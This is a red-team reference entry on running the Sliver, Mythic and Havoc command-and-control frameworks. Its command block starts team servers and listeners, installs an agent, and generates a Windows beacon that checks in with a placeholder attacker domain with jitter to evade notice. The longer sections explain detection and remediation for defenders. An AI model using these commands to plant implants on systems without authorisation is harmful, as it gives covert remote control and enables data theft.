---
id: COMM-C2-FRAMEWORK-USAGE-SLIVER-MYTHIC-HAVOC
title: "C2 Framework Usage (Sliver / Mythic / Havoc)"
category: command-and-control
attack: ["T1071", "T1573", "T1105"]
platforms: ["windows", "linux", "macos", "network"]
tags: ["sliver", "mythic", "havoc", "beacon"]
tools: ["sliver", "mythic", "havoc"]
risk: medium
---
# C2 Framework Usage (Sliver / Mythic / Havoc)

> **ATT&CK:** T1071, T1573, T1105 · **Category:** Command & Control · **Platforms:** windows, linux, macos, network · **OPSEC risk:** medium

## Overview

A command-and-control (C2) framework provides the operator a team server, listeners, and implant/agent generation so a red team can manage access to compromised hosts after initial access. Sliver (Go, cross-platform, mTLS/HTTP(S)/DNS/WireGuard), Mythic (containerized, agent-agnostic web UI), and Havoc (open-source, Demon agent) are the common open-source choices that replaced reliance on licensed Cobalt Strike for many engagements. You stand one up early in an engagement to get resilient, encrypted sessions and periodic beacons, then task implants for recon, lateral movement, and data collection strictly within an approved rules-of-engagement window.

## Commands

```bash
# Start the Sliver team server; the bundled single-player client is launched with `sliver`.
sliver-server
# then: new-operator --name <USER> --lhost <LHOST>   # generate a multiplayer config to share
# Sliver: start an HTTPS C2 listener (also: `mtls --lport <LPORT>`, `dns --domains <DOMAIN>.`).
https --domain <DOMAIN> --lport 443
# Sliver: build an HTTPS beacon that checks in every ~5 min with 90s jitter to blend in.
generate beacon --http https://<DOMAIN> --seconds 300 --jitter 90 --os windows --arch amd64 --save /tmp/
# Sliver: list active beacons and interact with one (use `sessions` for interactive mTLS sessions).
beacons
use <BEACON-ID>
info
# Mythic: launch the stack (web UI at https://127.0.0.1:7443) and install the Apollo (.NET) agent.
sudo ./mythic-cli start
sudo ./mythic-cli install github https://github.com/MythicAgents/apollo
# Havoc: start the team server; operators connect with the Havoc GUI client, create an HTTP(S) listener, then generate a Demon payload.
./havoc server --profile ./profiles/havoc.yaotl -v
```

## Detection & OPSEC

C2 implants produce periodic, low-variance check-in traffic that beaconing analytics (Zeek + RITA, Corelight, NDR) flag by inter-arrival regularity and connection count to a single destination. Default framework profiles ship recognizable artifacts: Sliver's default HTTP C2 headers/URIs, default/self-signed TLS certs and predictable JA3/JA3S fingerprints, and default Havoc/Mythic profiles all have public Suricata/YARA signatures. On the endpoint, implants are typically unsigned binaries that perform process injection or spawn suspicious children; Sysmon catches Event ID 1 (process create), 3 (network connect), 7 (image load of unusual DLLs), 8 (CreateRemoteThread), 10 (ProcessAccess), and 22 (DNS query). EDR memory scanning routinely detects in-memory Sliver/Havoc/Meterpreter stages. Staged payloads also generate an initial tool-transfer download that shows in proxy/web logs. Defenders should baseline normal per-host destination counts and alert on new long-lived single-destination flows.

## Remediation

Force all egress through an authenticated proxy and block direct outbound 80/443/53 from workstations and servers. Deploy TLS inspection and JA3/JA3S fingerprint blocking, and alert on known C2 fingerprints and default certificates. Run network beaconing detection (Zeek/RITA, NDR) to catch regular low-jitter connections and connections to newly-registered or uncategorized domains. Deploy EDR with behavioral + in-memory (YARA) detection for reflective loading and known agent artifacts, enable Sysmon with injection-focused rules, and enforce application allowlisting (WDAC/AppLocker) so unsigned implants cannot execute. Threat-hunt for long-lived connections and anomalous parent/child process chains, and retain NetFlow/proxy logs long enough to reconstruct beacon cadence after the fact.

## References

- https://attack.mitre.org/techniques/T1071/
- https://github.com/BishopFox/sliver/wiki
- https://docs.mythic-c2.net/

